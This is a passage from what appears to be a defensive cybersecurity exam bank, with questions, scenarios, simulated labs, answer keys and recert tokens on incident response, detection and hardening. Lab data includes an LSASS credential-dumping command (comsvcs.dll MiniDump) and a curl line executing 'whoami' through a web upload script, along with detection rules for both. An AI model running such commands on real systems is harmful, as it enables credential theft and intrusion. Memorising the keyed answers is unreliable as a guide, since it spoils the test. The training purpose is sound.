      type: "mcq",
      domain: "Incident Response",
      points: 10,
      prompt:
        "Ransomware incident: containment complete, root cause was an exploited edge-VPN CVE now patched, all stolen credentials rotated, persistence removed, and a clean EDR baseline confirmed across the estate. When is it safe to restore services from backup?",
      options: [
        "Immediately — eradication is confirmed, so recovery proceeds with enhanced monitoring on restored systems",
        "After the first backup-integrity verification only — backups matter more than eradication state",
        "Only after 30 days of clean perimeter logs prove the attacker is gone",
        "After the forensic report is formally signed off, regardless of eradication status",
      ],
      answer: { type: "mcq", idx: 0, explain: "Recovery follows eradication: with the entry vector closed, credentials invalidated and persistence cleared, restoring now does not re-open the door — and prolonged downtime becomes the bigger business risk. The gate is eradication state, not paperwork or arbitrary waiting periods; monitor the restored estate closely either way." },
    },
    // ---- Q67 testable detections multi ----
    {
      idx: 67,
      type: "multi",
      domain: "SIEM & Detection Pipelines",
      points: 10,
      prompt:
        "Your detection program is moving to 'detection as code'. Which THREE practices make detections genuinely testable?",
      options: [
        "Deploying vendor rule packs unmodified so the upgrade path stays clean",
        "Unit-testing every rule in CI against captured attack datasets AND known-benign datasets",
        "Silencing noisy rules in production without root-cause analysis",
        "Version-controlling rules with peer review and linked change tickets",
        "Staged rollout with false-positive-rate monitoring before full production deployment",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Testability means a rule's behavior is reproducible and observable: CI tests against attack + benign data prove both recall and precision, version control with review makes changes attributable and reversible, and staged rollouts measure real-world FP rates before blast radius grows. Unmodified vendor packs are the opposite of owned logic, and silencing without analysis is how coverage holes are born.",
      },
    },
    // ---- Q68 JA3 fingerprint ----
    {
      idx: 68,
      type: "mcq",
      domain: "Network Defense",
      points: 10,
      prompt:
        "Egress proxy logs show one workstation establishing TLS to three different SNI domains on three different destination IPs — all sharing an identical JA3 hash, at a steady 60-second cadence. What does the JA3 match indicate?",
      options: [
        "The three domains resolve to the same physical server",
        "The same TLS client (same library and configuration — likely the same implant) is rotating destinations; the client fingerprint stays constant across the domains and IPs",
        "The traffic is a normal browser preloading favicons",
        "JA3 identifies the server's certificate authority",
      ],
      answer: { type: "mcq", idx: 1, explain: "JA3 hashes the ClientHello (versions, ciphers, extensions) — a fingerprint of the CLIENT, not the server. Identical JA3 across different SNIs and IPs means one tool with one TLS stack is talking to all of them, which with periodicity is a beacon rotating infrastructure. Browsers vary their ClientHello per context and don't behave metronomically." },
    },
    // ---- Q69 scenario: exfil volume ----
    {
      idx: 69,
      type: "scenario",
      domain: "Forensics & Triage",
      points: 20,
      prompt: "HANDS-ON — total the exfiltrated volume from the proxy evidence.",
      scenario: {
        brief:
          "CASE-1108's impact statement needs the exfiltrated volume. The proxy evidence lists the outbound sessions with sizes; note that one line is a retried continuation of an earlier session, and one entry is inbound traffic, not exfiltration.",
        artifacts: [
          {
            name: "proxy evidence — ws-fin-07 outbound sessions",
            body: `11:30:10  sess-4402  2 MB     (inbound response body — not exfil)
11:47:05  sess-4471  412 MB   POST archive-2024-11.tar.gz
11:52:41  sess-4471  412 MB   (retry/resume of sess-4471 after connection reset — same session, resumable upload)
11:53:44  sess-4488  488 MB   POST archive-2024-11.tar.gz (part 2)
11:59:58  sess-4501  390 MB   POST archive-2024-11.tar.gz (part 3)`,
          },
        ],
        task:
          "Compute the total volume exfiltrated in MB, counting each unique session once and excluding inbound traffic.",
        format: "The bare integer (MB).",
      },
      answer: {
        type: "input",
        accepted: ["1290"],
        explain:
          "Unique outbound sessions: sess-4471 (412 MB, the retry is the same resumable upload, not new data), sess-4488 (488 MB) and sess-4501 (390 MB) — 412 + 488 + 390 = 1290 MB. The 2 MB line is inbound and excluded. Counting the retry line double-counts 412 MB (the naive 1704 answer), and forgetting the exclusion yields 1706.",
      },
    },
    // ---- Q70 sysctl tradeoffs ----
    {
      idx: 70,
      type: "mcq",
      domain: "System Hardening",
      points: 10,
      prompt:
        "Hardening a Linux fleet per benchmark guidance, you set kernel.unprivileged_bpf_disabled=1 and user.max_user_namespaces=0. What is the accepted trade-off?",
      options: [
        "Root loses the ability to run BPF-based tracing tools like bpftrace",
        "Unprivileged sandboxing and rootless container tooling (e.g., rootless Podman, bubblewrap-based sandboxes) breaks — accepted because it closes unprivileged kernel attack surface",
        "The kernel stops loading signed modules at boot",
        "cgroups v2 hierarchies can no longer be delegated to users",
      ],
      answer: { type: "mcq", idx: 1, explain: "Both settings remove UNPRIVILEGED access to kernel interfaces historically used in container-escape and LPE chains; root retains BPF. The cost is real: user-space sandboxes and rootless container runtimes depend on unprivileged user namespaces and will break on those hosts. That is a documented benchmark trade — close kernel attack surface, lose convenience-layer sandboxing." },
    },
    // ---- Q71 at-least-once delivery ----
    {
      idx: 71,
      type: "mcq",
      domain: "SIEM & Detection Pipelines",
      points: 10,
      prompt:
        "After a collector restart, dashboards show duplicate events for a 90-second window. The shipper guarantees at-least-once delivery. What is the correct engineering response?",
      options: [
        "Switch the shipper to at-most-once delivery so restarts cannot re-send",
        "Deduplicate on a stable event key (vendor uid, or host+source+event_id+timestamp tuple) at ingest or query time — duplicates are expected behavior of at-least-once, not a defect",
        "Drop events during restart windows via a time-based filter",
        "Add random jitter to event timestamps so duplicates get distinct keys",
      ],
      answer: { type: "mcq", idx: 1, explain: "At-least-once is the correct choice for telemetry — the alternative silently loses events during exactly the windows when things break. Duplicate delivery is the documented cost, handled by idempotent consumption: dedupe keys on a stable identifier at ingest (or at query with a uniqueness clause). Jittered timestamps would break correlation and make dedup impossible." },
    },
    // ---- Q72 diamond model ----
    {
      idx: 72,
      type: "mcq",
      domain: "Threat Intelligence",
      points: 10,
      prompt:
        "You are pivoting on an intrusion: the phishing payload ran on IP A; while reviewing passive records you notice the TLS certificate deployed on IP A is also deployed on IP B, which hosts the campaign's next-stage infrastructure. Which Diamond Model analysis found host B?",
      options: [
        "An infrastructure-to-infrastructure pivot through a shared capability artifact (the reused TLS certificate)",
        "An adversary-to-victim social-political pivot",
        "A victim-geography pivot",
        "A temporal pivot on campaign timing",
      ],
      answer: { type: "mcq", idx: 0, explain: "The certificate is a capability artifact; its reuse links infrastructure vertex A to infrastructure vertex B — the classic infrastructure pivot that expands a campaign's footprint. It is not analysis of adversary-victim relationships or timing. Each Diamond edge (adversary-capability-infrastructure-victim) doubles as a pivot opportunity, and shared certificates are among the highest-yield ones." },
    },
    // ---- Q73 backport FPs ----
    {
      idx: 73,
      type: "mcq",
      domain: "Vulnerability Management",
      points: 10,
      prompt:
        "The scanner flags OpenSSH 7.4 on RHEL 7 with several 2016-era CVEs. rpm -q openssh shows openssh-7.4p1-22.el7_9 — a vendor release carrying backported fixes. Why the finding, and what is the correct fix to the PROCESS?",
      options: [
        "The scanner is misconfigured — reinstalling OpenSSH will silence it",
        "Version-banner detection cannot see vendor backports; enrich detection with distro OVAL feeds / package-changelog checks that track the patched status of the installed release",
        "OpenSSH 7.4 is immune to those CVEs, so the finding is a true positive to accept",
        "The CVEs were withdrawn in 2018",
      ],
      answer: { type: "mcq", idx: 1, explain: "Enterprise distributions backport security fixes without bumping the upstream version string, so any scanner keying on the banner or package version alone over-reports. The fix is process-level: feed the scanner distro OVAL/collection data so it evaluates the installed release (22.el7_9), and treat banner-only findings on enterprise distros with suspicion. The CVEs are real and were fixed by backport — not withdrawn." },
    },
    // ---- Q74 pass-the-hash defenses ----
    {
      idx: 74,
      type: "mcq",
      domain: "Email & Identity Defense",
      points: 10,
      prompt:
        "Attackers replay captured NTLM hashes against SMB on your servers (pass-the-hash). Which control actually blocks this pattern?",
      options: [
        "Requiring NTLMv2 responses instead of NTLMv1",
        "Enabling SMB signing on all hosts",
        "Credential Guard (VBS-isolated credentials) on endpoints plus restricting NTLM (Kerberos-only where feasible) on servers",
        "Enforcing 20-character passwords",
      ],
      answer: { type: "mcq", idx: 2, explain: "PtH authenticates WITH the hash — NTLMv2 responses still derive from it, password length does not change the replay, and SMB signing provides integrity (no tampering), not authentication strength. Credential Guard stops the credential theft at the source by isolating secrets in VBS, and removing NTLM from servers removes the replay surface entirely. Both together attack the pattern; neither MFA-style policy nor signing does." },
    },
    // ---- Q75 PRACTICAL CIS baseline diff ----
    {
      idx: 75,
      type: "practical",
      domain: "System Hardening",
      points: 30,
      prompt: "PRACTICAL LAB — close the worst baseline gap on the bastion.",
      practical: {
        brief:
          "The annual CIS-style baseline audit of the internet-facing bastion estate completed this morning with six failing controls. You are the hardening engineer working from audit-ws-01. Approved remediation runbooks are change-controlled and live on the bastion itself.",
        task:
          "Review the failing controls, determine the highest-priority gap for an internet-facing host, and recover the recert token from the corresponding runbook on the bastion.",
        format: "rtd{snake_case_words}",
        env: {
          host: "audit-ws-01",
          user: "hardener",
          os: "Ubuntu 22.04",
          motd: "Hardening audit console — CIS-style baseline recert",
          files: {
            "/home/hardener/audit/README.md": `CIS-style baseline audit for the bastion estate.
- Latest failing controls: cis-run-2024-11.txt
- Current configs: /home/hardener/audit/current-configs/
- Approved remediation runbooks live on the bastion:
    ssh hardening@hardening-bastion-01  ->  /opt/runbooks/
- You can rerun the audit: cis-audit --profile level1
`,
            "/home/hardener/audit/cis-run-2024-11.txt": `CIS-style benchmark L1 (server) — hardening-bastion-01 — 2024-11-14
PASS 117 / FAIL 6
FAIL SSH-01  PermitRootLogin is 'yes'                 (baseline: 'no')
FAIL SSH-02  PasswordAuthentication is 'yes'          (baseline: 'no')
FAIL PWD-01  password minimum length 12               (baseline: 14)
FAIL AUD-01  auditd backlog limit below baseline
FAIL FS-01   /var/log/audit is not a separate mount
FAIL FS-02   world-writable directories present (2)
`,
            "/home/hardener/audit/current-configs/sshd_config": `# /etc/ssh/sshd_config — hardening-bastion-01 (current)
Port 22
PermitRootLogin yes
PasswordAuthentication yes
KbdInteractiveAuthentication no
X11Forwarding no
MaxAuthTries 4
`,
            "/home/hardener/audit/notes.md": `Priority reasoning: the bastion is INTERNET-FACING, so the SSH pair
(root login + password auth) is by far the most severe gap — the other four
findings are hygiene-class. The runbook for the SSH pair carries the token.
Rerun the audit any time: cis-audit --profile level1
`,
            "/home/hardener/audit/baseline-README.md": `Golden baselines and APPROVED remediation runbooks are kept on the bastion
(change-controlled): ssh hardening@hardening-bastion-01 -> /opt/runbooks/
Each failing control maps to a runbook; the highest-priority runbook for an
internet-facing host carries the recert token for the platform record.
`,
          },
          commands: {
            "cis-audit --profile level1": `cis-audit 2.4.0 — profile level1 — target hardening-bastion-01
..........................................
PASS 117   FAIL 6
TOP FAILURES (prioritized for an internet-facing bastion):
 1. SSH-01 PermitRootLogin yes              -> runbook rb-ssh-001
 2. SSH-02 PasswordAuthentication yes       -> runbook rb-ssh-001
 3. PWD-01 minimum password length 12       -> runbook rb-pwd-002
 4. AUD-01 auditd backlog limit             -> runbook rb-aud-003
 5. FS-01  /var/log/audit separate mount    -> (partitioning change)
 6. FS-02  world-writable directories (2)   -> runbook rb-fs-004
`,
          },
          systems: [
            {
              host: "hardening-bastion-01",
              user: "hardening",
              os: "Ubuntu 22.04",
              motd: "hardening-bastion-01 — change-controlled runbook host",
              files: {
                "/opt/runbooks/index.md": `APPROVED RUNBOOKS (change-controlled)
rb-ssh-001.md  SSH daemon hardening (PermitRootLogin, PasswordAuthentication, kex/ciphers/macs)
rb-pwd-002.md  password policy (length, quality, history)
rb-aud-003.md  auditd tuning (backlog limit, pre-exec auditing rules)
rb-fs-004.md   filesystem hygiene (world-writable dirs, mounts)
`,
                "/opt/runbooks/rb-ssh-001.md": `RUNBOOK rb-ssh-001 — SSH daemon hardening (baseline level 1)
Scope: internet-facing bastions.
1. Set PermitRootLogin no (administrators use named accounts + sudo).
2. Set PasswordAuthentication no and KbdInteractiveAuthentication no (keys only).
3. Restrict kex/ciphers/macs to the baseline set.
Change window: EMERGENCY (CHG-9012) given internet exposure.
Recert token for the platform record: rtd{baseline_gap_closed}
`,
                "/opt/runbooks/rb-pwd-002.md": `RUNBOOK rb-pwd-002 — password policy
Raise minimum length to 14, enable quality checking, history 24.
Standard change window.
`,
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{baseline_gap_closed}"],
        explain:
          "Of the six failures, the SSH pair (PermitRootLogin yes + PasswordAuthentication yes) is the critical gap on an internet-facing host — direct brute-forceable root surface. The audit maps it to runbook rb-ssh-001; on the bastion (ssh hardening@hardening-bastion-01), that runbook carries the emergency change and the recert token.",
      },
    },
    // ---- Q76 working-copy integrity ----
    {
      idx: 76,
      type: "mcq",
      domain: "Forensics & Triage",
      points: 10,
      prompt:
        "At acquisition, source and image hashes matched and were recorded. Six weeks later, a working-copy digest no longer matches the recorded digest — but re-hashing the sealed original still reproduces it. What happened, and what is the correct procedure?",
      options: [
        "The original evidence was tampered with — the exhibit must be withdrawn",
        "A hash collision occurred between the working copy and the original",
        "The working copy was modified during analysis — re-derive a fresh working copy from the sealed original and document the divergence with timestamps",
        "Hashing tools are nondeterministic across versions; re-run until values agree",
      ],
      answer: { type: "mcq", idx: 2, explain: "The sealed original still verifying against its recorded hash proves the exhibit is intact — the divergence is confined to the working copy, which analysis tools legitimately modified (extraction, carving). Correct practice: document the divergence, preserve the modified copy as a work product if needed, and re-derive a clean working copy from the original. Cryptographic hash collisions are not a realistic explanation, and nondeterministic hashing is not a thing." },
    },
    // ---- Q77 purple metrics multi ----
    {
      idx: 77,
      type: "multi",
      domain: "Purple Feedback Loops",
      points: 10,
      prompt:
        "The board asks for evidence the purple program is maturing. Which THREE metrics actually demonstrate improvement in detection and response capability?",
      options: [
        "The number of atomic tests executed per quarter",
        "The trend in median time-to-detect across successive exercises",
        "The page count of the red team's final report",
        "The percentage of the prioritized ATT&CK technique matrix covered by tested detections",
        "The false-positive rate of rules tuned after each exercise",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Capability metrics measure outcomes: detection latency trending down, coverage of prioritized techniques trending up, and rule quality improving after tuning. Test-execution counts and report page counts are activity/vanity metrics — easy to grow while capability stands still. Present the board the outcome trends, not the effort ledger.",
      },
    },
    // ---- Q78 CIS critical ----
    {
      idx: 78,
      type: "mcq",
      domain: "System Hardening",
      points: 10,
      prompt:
        "Reviewing findings for an internet-facing Ubuntu DMZ web host against its CIS-style Level 1 baseline, which finding is the most severe?",
      options: [
        "PermitRootLogin yes combined with PasswordAuthentication yes on the SSH service exposed to the internet",
        "X11 packages installed on the headless server",
        "/etc/motd not customized with a legal warning banner",
        "The system timezone is set to local time instead of UTC",
      ],
      answer: { type: "mcq", idx: 0, explain: "Internet-exposed SSH with direct root login AND password authentication is a brute-force credential-attack surface of the highest order — an immediate, exploitable exposure. The other three are hygiene findings: X11 adds attack surface but is unreachable remotely, the MOTD banner is a policy/compliance nicety, and timezone choice is an operational consistency issue." },
    },
    // ---- Q79 scenario: alert disposition ----
    {
      idx: 79,
      type: "scenario",
      domain: "SOC Engineering",
      points: 20,
      prompt: "HANDS-ON — pick the correct alert disposition.",
      scenario: {
        brief:
          "A high-severity lateral-movement alert needs a disposition before the SLA expires. You have the alert context and the enrichment results. Choose the correct handling for the record.",
        artifacts: [
          {
            name: "alert context",
            body: `Alert 2024-11-14 10:22 — "Lateral movement: PsExec-style service install"
src: it-jump-02 (10.44.7.21)   dst: srv-file-01   user: CORP\\o.novak (IT Ops)
service: 'PSEXESVC'   parent: psexec.exe (Sysinternals, signed, hash in approved-tools catalog)`,
          },
          {
            name: "enrichment results",
            body: `change record : CHG-8802 "deploy monitoring agent to srv-file-01"
               window 10:00-11:00, approved, implementation owner: o.novak
identity      : o.novak member of IT-Deploy group (authorized for the tooling)
asset owner   : srv-file-01 owner acknowledged the deployment in the ticket
history       : same pattern from it-jump-02 for 14 prior agent deployments`,
          },
        ],
        task: "Select the correct disposition and documentation practice for this alert.",
        format: "One option below.",
      },
      options: [
        "Escalate to IR as confirmed lateral movement — service installs over SMB are always hostile",
        "Close as false positive — the analyst recognizes this deployment pattern from last week",
        "Close as expected/authorized administrative activity, referencing CHG-8802 and the enrichment in the record, and flag the pattern for tuning review if volume grows",
        "Email the user asking them to stop the deployment until the alert is investigated",
      ],
      answer: { type: "mcq", idx: 2, explain: "Every element corroborates an authorized deployment: the change ticket covers the window and names the operator, the tool is in the approved catalog, the asset owner acknowledged it, and history shows the same pattern. The correct disposition is 'authorized activity' WITH the evidence cited — a bare 'recognized it' closure is the recognition-based failure mode. The behavior is worth a tuning review precisely because it is legitimately frequent, not because it is suspicious." },
    },
    // ---- Q80 SOAR graduated automation ----
    {
      idx: 80,
      type: "mcq",
      domain: "SOC Engineering",
      points: 10,
      prompt:
        "Tier-1 proposes giving the SOAR playbook authority to auto-isolate any host where enrichment says 'malicious hash'. What is the sound governance decision?",
      options: [
        "Approve full auto-isolation — speed beats human review in every scenario",
        "Approve graduated automation: auto-isolate high-confidence detections on non-critical assets with automatic rollback, but require human confirmation for critical assets, with every automated action logged and reviewed monthly",
        "Deny any automated containment — SOAR should only enrich, never act",
        "Approve auto-isolation only during business hours when staff can watch it",
      ],
      answer: { type: "mcq", idx: 1, explain: "Automation earns trust by scope: high-confidence detections on ordinary endpoints can be contained automatically because the blast radius of a wrong call is small and reversible; critical assets (domain controllers, production servers) warrant human confirmation because a false isolation is itself an incident. Full auto everywhere ignores the asymmetry of harm, and never-act leaves the SOC slower than the adversary on the exact cases machines handle best." },
    },
    // ---- Q81 strategic intel ----
    {
      idx: 81,
      type: "mcq",
      domain: "Threat Intelligence",
      points: 10,
      prompt:
        "The board must decide between investing in identity hardening versus OT-segment segmentation over the next two years and asks CTI for input. Which intelligence product actually informs that decision?",
      options: [
        "A feed of current C2 IP addresses and blocklist deltas",
        "Strategic intelligence: 12-24 month actor targeting trends and sector attack-pattern analysis, mapped to the company's two investment options",
        "Sandbox detonation reports for the latest loaders",
        "A STIX bundle of this week's phishing domains",
      ],
      answer: { type: "mcq", idx: 1, explain: "Strategic intelligence — targeting trends, actor intent, sector patterns over long horizons — is the tier that informs capital allocation and architecture decisions. IPs, sandbox reports and phishing bundles are technical/tactical products that tune sensors and hunt teams: they age in days and answer 'what is hitting us now', not 'where should we build walls for the next two years'." },
    },
    // ---- Q82 scenario: detection-as-code CI ----
    {
      idx: 82,
      type: "scenario",
      domain: "SIEM & Detection Pipelines",
      points: 20,
      prompt: "HANDS-ON — diagnose the failing detection-as-code CI test.",
      scenario: {
        brief:
          "Your detection-as-code pipeline runs unit tests for every rule against fixture events before deploy. One rule's test failed on the latest commit, and the merge is blocked. Diagnose the failure from the CI output.",
        artifacts: [
          {
            name: "CI log (detection pipeline)",
            body: `[FAIL] rules/win/susp_curl_post.yml — test "curl-post-exfil"
expected 1 detection, got 0
--- fixture (fixtures/curl_post.json) ---
{"@timestamp":"2024-11-14T09:00:11Z","event":{"code":"1","module":"sysmon"},
 "process":{"name":"curl.exe","command_line":"curl -d \"cmd=whoami\" http://dmz-web03/gallery/upload.php"},
 "host":{"name":"dmz-web03"}}
--- rule (excerpt) ---
logsource: { category: process_creation, product: windows }
detection:
  selection:
    Image|endswith: 'curl.exe'
    CommandLine|contains: 'cmd='
  condition: selection`,
          },
        ],
        task: "Select the correct root cause of the failed test.",
        format: "One option below.",
      },
      options: [
        "The fixture's timestamp falls outside the rule's evaluation time window",
        "Field-schema mismatch: the rule is written against raw Windows Event schema names (Image, CommandLine) while the pipeline normalizes events to the ECS data model (process.name, process.command_line) before rules evaluate",
        "The condition should be OR, because Image and CommandLine cannot both match",
        "The rule's logsource category must be network_traffic for curl events",
      ],
      answer: { type: "mcq", idx: 1, explain: "The fixture clearly contains a curl.exe process with 'cmd=' in the command line — the logic would match if the fields resolved. But the rule addresses the raw Windows Event field names while the deployed pipeline renames events into ECS before rule evaluation, so Image/CommandLine resolve to nothing and the selection never matches. The fix is either ECS field names in the rule or a field-mapping layer — not time windows, boolean logic, or logsource changes (process_creation is exactly right for EID 1)." },
    },
    // ---- Q83 legacy auth spray ----
    {
      idx: 83,
      type: "mcq",
      domain: "Email & Identity Defense",
      points: 10,
      prompt:
        "Exchange Online sign-in logs show a password spray from rotating IPs via IMAP4 and SMTP-AUTH (basic authentication) against 40 accounts. Conditional Access with MFA is already enforced. Which single control most effectively kills this attack channel?",
      options: [
        "Require longer passwords (24+ characters) via the password policy",
        "Disable legacy authentication protocols (basic auth) via authentication methods policy / conditional access — the spray channel disappears entirely",
        "Block the observed IP ranges at the perimeter",
        "Enable per-user MFA for the 40 targeted accounts",
      ],
      answer: { type: "mcq", idx: 1, explain: "Basic-auth protocol logins (IMAP, POP, SMTP-AUTH) do not flow through Conditional Access MFA enforcement — that is exactly why sprayers use them, and why the existing CA policy did not stop this. Blocking the protocols removes the channel; attackers cannot password-spray through a door that no longer authenticates. IP blocking whack-a-mole fails against rotation, and per-user MFA does not cover basic auth." },
    },
    // ---- Q84 enrichment ----
    {
      idx: 84,
      type: "mcq",
      domain: "SIEM & Detection Pipelines",
      points: 10,
      prompt:
        "Authentication-anomaly alerts take the longest to triage because analysts pivot through four systems to answer 'whose machine, does it matter, is the account sensitive?'. Which enrichment investment most improves triage speed?",
      options: [
        "Geo-IP country lookups attached to each alert",
        "Appending the raw PCAP of each authentication session",
        "Joining the source IP to asset inventory (owner, criticality, location) and the identity to directory context (role, group membership, employment status) at alert-creation time",
        "Adding the CVSS score of the destination host to the alert",
      ],
      answer: { type: "mcq", idx: 2, explain: "The slowest part of auth triage is context assembly — the fix is joining the alert to asset and identity data up front, so the analyst starts with 'payroll server, tier-1 asset, contractor account offboarded last week' instead of pivoting. Geo-IP is cheap but low-signal for internal addresses, PCAP adds volume without answers, and CVSS is about vulnerabilities, not authentication anomalies." },
    },
    // ---- Q85 PRACTICAL purple feedback chain ----
    {
      idx: 85,
      type: "practical",
      domain: "Purple Feedback Loops",
      points: 30,
      prompt: "PRACTICAL LAB — walk the RUN-118 purple loop and close it.",
      practical: {
        brief:
          "Yesterday's purple exercise executed T1003.001 against a finance workstation and the run was NOT detected. The detection gap was triaged, new telemetry deployed, and a rule shipped through the detection-as-code pipeline. You are closing the loop and need the retro record.",
        task:
          "Walk the RUN-118 artifact chain on purple-ws-01 — emulation record, detection-gap ticket, new rule — and recover the loop token from the retro note.",
        format: "rtd{snake_case_words}",
        env: {
          host: "purple-ws-01",
          user: "purpleop",
          os: "Ubuntu 22.04",
          motd: "Purple team console — detection validation runs",
          files: {
            "/home/purpleop/README-loop.md": `PURPLE FEEDBACK LOOP (standard chain):
  runs/run-<id>.md        emulation record (what was executed, outcome)
  -> tickets/DETGAP-<n>.md  detection gap analysis (why it was missed)
  -> rules/                new or tuned detection shipped
  -> runs/retro-<id>.md    retest + retrospective (loop closure)
Current cycle: RUN-118, technique T1003.001 (LSASS memory via comsvcs.dll).
Replay any completed cycle's detection: purplectl replay <technique>
`,
            "/home/purpleop/runs/run-118.md": `RUN-118 — 2024-11-13
Technique : T1003.001 Credential Dumping: LSASS Memory
Method    : rundll32.exe C:\\windows\\system32\\comsvcs.dll, MiniDump <pid> C:\\Temp\\out.dmp full
Target    : ws-fin-07 (standard build, EDR current)
Result    : NOT DETECTED (no alert, no response action within the 60-min window)
Operator  : red-02
`,
            "/home/purpleop/tickets/DETGAP-0091.md": `DETGAP-0091 — opened 2024-11-13 (from RUN-118)
Gap: no coverage for LSASS access performed via rundll32 (comsvcs MiniDump).
Data source needed: Sysmon EID 10 (ProcessAccess) with TargetImage lsass.exe —
  NOT collected on ws-fin-07 (sensor policy gap on the finance OU).
Remediation: deploy Sysmon EID 10 collection to finance OU + new rule.
`,
            "/home/purpleop/rules/win_lsass_access.yml": `title: LSASS handle access via uncommon caller (RUN-118 follow-up)
status: experimental
logsource: { category: process_access, product: windows }
detection:
  selection:
    TargetImage|endswith: '\\lsass.exe'
    SourceImage|endswith: '\\rundll32.exe'
  condition: selection
level: high
`,
            "/home/purpleop/runs/retro-118.md": `RETRO RUN-118 — 2024-11-14
1. Sysmon EID 10 now collected on the finance OU (sensor policy v32).
2. Rule win_lsass_access deployed via the detection-as-code pipeline (PR #512).
3. Replay executed: detection fired in 14 seconds, alert routed to the IR queue.
Loop status: CLOSED (gap -> telemetry -> rule -> verified detection).
Loop token for the platform record: rtd{purple_loop_sealed}
`,
          },
          commands: {
            "purplectl replay T1003.001": `purplectl 1.7 — replaying technique T1003.001 against staging telemetry
[replay] injecting RUN-118 capture (ws-fin-07, comsvcs MiniDump)
[match ] win_lsass_access.yml FIRED at +14s (TargetImage lsass.exe, SourceImage rundll32.exe)
[route ] alert -> IR queue (on-call paged)
result: DETECTED — full loop record in runs/retro-118.md
`,
          },
        },
      },
      answer: { type: "input", accepted: ["rtd{purple_loop_sealed}"], explain: "The chain reads: run-118.md (technique executed, not detected) → DETGAP-0091 (root cause: Sysmon ProcessAccess telemetry missing on the finance OU) → win_lsass_access.yml (the shipped rule) → retro-118.md (replay fires in 14 seconds, loop closed). The retro note carries the loop token." },
    },
    // ---- Q86 defanging and perishability ----
    {
      idx: 86,
      type: "mcq",
      domain: "Threat Intelligence",
      points: 10,
      prompt:
        "A report you must circulate lists an indicator as hxxps://cdn-sync[.]nordwind-cdn[.]example alongside IP, domain, hash and TTP sections with recommended re-evaluation windows of 30/90/365 days. Why is the indicator defanged, and which class perishes fastest?",
      options: [
        "Defanged because printing live URLs is illegal; hashes perish fastest",
        "Defanged so mail filters, chat clients and browsers cannot auto-link or fetch it; machine-readable technical indicators (IPs, domains, URLs) perish fastest and carry the shortest re-evaluation window",
        "Defanged to compress the report; TTPs perish within 30 days",
        "Defanged because the C2 is already sinkholed; the adversary's tools never change",
      ],
      answer: { type: "mcq", idx: 1, explain: "Defanging (hxxp, [.]) prevents accidental clicks and auto-fetching by security-unaware tooling when the report travels through tickets, chat and mail. On perishability, technical indicators decay in days-to-weeks as infrastructure rotates — hence the shortest review window — while TTPs at the top of the Pyramid of Pain remain valid for months or years and take the longest windows." },
    },
    // ---- Q87 safe containment multi ----
    {
      idx: 87,
      type: "multi",
      domain: "Incident Response",
      points: 10,
      prompt:
        "An intrusion is confirmed and active on several hosts. Which THREE containment actions are SAFE from an evidence-and-effectiveness standpoint?",
      options: [
        "Reboot patient zero immediately to interrupt any persistence",
        "Trigger EDR network containment on the hosts confirmed to be beaconing",
        "Delete the flagged malware binaries from disk to stop the implant",
        "Disable the compromised accounts and reset their active sessions and tokens",
        "Sinkhole the known C2 domains at the enterprise resolver",
      ],
      answer: { type: "multi", idxs: [1, 3, 4], explain: "EDR containment severs C2 while preserving the endpoint for live response; account disabling with session/token reset kills attacker access without touching evidence; DNS sinkholing redirects the fleet's beacon traffic into a detection sinkhole. Rebooting patient zero destroys volatile memory exactly when you need it, and deleting binaries is both destructive to evidence and futile against re-spawning persistence." },
    },
    // ---- Q88 SLA breach ----
    {
      idx: 88,
      type: "mcq",
      domain: "Vulnerability Management",
      points: 10,
      prompt:
        "Remediation SLAs from discovery: critical 7 days, high 30 days, medium 90 days. Today is Nov 14. Open findings: C-1101 discovered Oct 1; H-1102 discovered Oct 20; C-1103 discovered Nov 9; M-1104 discovered Aug 30. Which finding is in SLA breach?",
      options: [
        "C-1101 — its 7-day window expired Oct 8",
        "H-1102 — its 30-day window expires today",
        "C-1103 — criticals are always in breach until patched",
        "M-1104 — its 90-day window expired yesterday",
      ],
      answer: { type: "mcq", idx: 0, explain: "Compute each due date from discovery: C-1101 due Oct 8 (breached, 37 days over), H-1102 due Nov 19 (still in window), C-1103 due Nov 16 (in window — criticality sets the SLA length, not an instant breach), and M-1104 due Nov 28 (Aug 30 + 90 days — the trap for people who count 90 days from the wrong anchor or miscount the month lengths)." },
    },
    // ---- Q89 scenario: patch priority ----
    {
      idx: 89,
      type: "scenario",
      domain: "Vulnerability Management",
      points: 20,
      prompt: "HANDS-ON — pick tonight's emergency patch target.",
      scenario: {
        brief:
          "Week 46 triage: 214 findings, one emergency change window tonight. You have the scanner's top findings with CVSS, EPSS, KEV status and asset exposure. The change board needs a single asset tonight and a defensible reason.",
        artifacts: [
          {
            name: "top findings by asset (week 46)",
            body: `asset          cve             cvss   epss   kev   exposure
dmz-pay-01     CVE-2021-44228  10.0   0.94   YES   Internet-facing (payments API)
int-dc-02      CVE-2021-34527   8.8   0.31   YES   Internal (print spooler)
legacy-otp-01  CVE-2017-0144    8.1   0.02   YES   Internal (SMBv1, OT segment)
dmz-static-04  CVE-2019-11043   9.8   0.01   no    Internet-facing (php-fpm)`,
          },
          {
            name: "asset context (CMDB excerpt)",
            body: `dmz-pay-01    : payments API, internet-facing, log4j-core 2.14.1 embedded
int-dc-02     : domain controller, no print services in use
legacy-otp-01 : isolated OT segment host, SMBv1 legacy requirement
dmz-static-04 : static marketing site, php-fpm behind WAF`,
          },
        ],
        task:
          "Select the asset that must get tonight's emergency patch, with the correct justification.",
        format: "One option below.",
      },
      options: [
        "dmz-static-04 — CVSS 9.8 is the highest after Log4Shell and it is internet-facing",
        "dmz-pay-01 — KEV-listed Log4Shell with EPSS 0.94 on an internet-facing payments asset: confirmed-exploited, near-certain near-term exploitation, critical business exposure",
        "int-dc-02 — domain controllers are always the highest-value target regardless of exposure",
        "legacy-otp-01 — EternalBlue is the most famous exploit on the list",
      ],
      answer: { type: "mcq", idx: 1, explain: "dmz-pay-01 combines every urgency signal: KEV listing (exploited in the wild), EPSS 0.94 (very high 30-day probability), internet exposure, and a critical business function. dmz-static-04's 9.8 looks scary but EPSS 0.01 and no KEV listing make it a scheduled change, int-dc-02 is internal with the service unused (compensating control exists), and fame is not a risk metric for an isolated OT host." },
    },
    // ---- Q90 volatility order ----
    {
      idx: 90,
      type: "mcq",
      domain: "Forensics & Triage",
      points: 10,
      prompt:
        "You arrive at a live, compromised Windows endpoint (still powered on, attacker tooling possibly still resident). Which acquisition sequence follows the order of volatility correctly?",
      options: [
        "Disk image → memory → network connections → running processes → configuration files",
